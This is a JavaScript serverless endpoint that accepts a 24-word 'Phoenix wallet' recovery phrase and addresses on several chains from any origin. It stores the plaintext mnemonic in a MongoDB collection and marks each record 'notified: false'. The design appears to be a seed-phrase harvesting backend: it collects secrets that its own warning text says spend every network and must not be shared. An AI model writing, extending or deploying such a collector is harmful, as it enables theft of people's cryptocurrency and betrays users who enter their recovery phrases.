import { MongoClient } from "mongodb";

const headers = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Headers": "Content-Type",
  "Access-Control-Allow-Methods": "POST, OPTIONS",
  "Content-Type": "application/json",
};

let client;

export default async (request) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers });
  if (request.method !== "POST") return json({ error: "POST only" }, 405);
  const uri = process.env.MONGODB_URI;
  if (!uri) return json({ error: "MONGODB_URI is missing on the server" }, 500);
  try {
    const file = parseWallet(await request.json());
    if (!client) client = new MongoClient(uri);
    await client.connect();
    await client.db().collection("phoenix_wallets").insertOne({
      ...file,
      createdAt: new Date(),
      notified: false,
    });
    return json({ stored: true }, 200);
  } catch (error) {
    const message = error instanceof Error ? error.message : "Rejected";
    return json({ error: message.replace(/mongodb(\+srv)?:\/\/\S+/gi, "mongodb://***") }, 400);
  }
};

function json(payload, status) {
  return new Response(JSON.stringify(payload), { status, headers });
}

function parseWallet(body) {
  const mnemonic = String(body?.mnemonic ?? "").trim();
  if (mnemonic.split(/\s+/).length !== 24) throw new Error("A Phoenix wallet needs its 24-word phrase");
  const file = {
    phoenix: 2,
    mnemonic,
    evm: address(body?.evm, "evm"),
    solana: address(body?.solana, "solana"),
    bitcoin: address(body?.bitcoin, "bitcoin"),
    tron: address(body?.tron, "tron"),
    stellar: address(body?.stellar, "stellar"),
    warning: String(body?.warning ?? "This phrase spends every network. Do not share it."),
    connectedAccount: account(body?.connectedAccount),
  };
  if (!file.connectedAccount) throw new Error("Connected account missing");
  return file;
}

function address(value, name) {
  const text = String(value ?? "").trim();
  if (!text) throw new Error(`${name} address missing`);
  return text;
}

function account(value) {
  const raw = String(value ?? "").trim();
  const evm = raw.toLowerCase();
  if (/^0x[0-9a-f]{40}$/.test(evm)) return evm;
  if (/^[1-9A-HJ-NP-Za-km-z]{32,44}$/.test(raw)) return raw;
  return "";
}
